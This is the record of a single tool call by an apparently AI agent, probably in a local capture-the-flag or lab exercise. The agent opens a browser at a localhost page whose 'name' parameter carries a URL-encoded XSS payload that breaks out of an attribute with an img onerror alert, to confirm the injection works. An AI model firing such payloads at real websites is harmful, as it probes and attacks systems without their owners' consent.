# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用浏览器打开闭合属性注入 URL，读取 alert('XSS') 弹窗文本","directly_call_tool_name":"use_browser","directly_call_tool_params":{"op":"open","session":"xss104","timeout":20,"url":"http://127.0.0.1:33066/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E"},"identifier":"browser_verify_alert"}
```

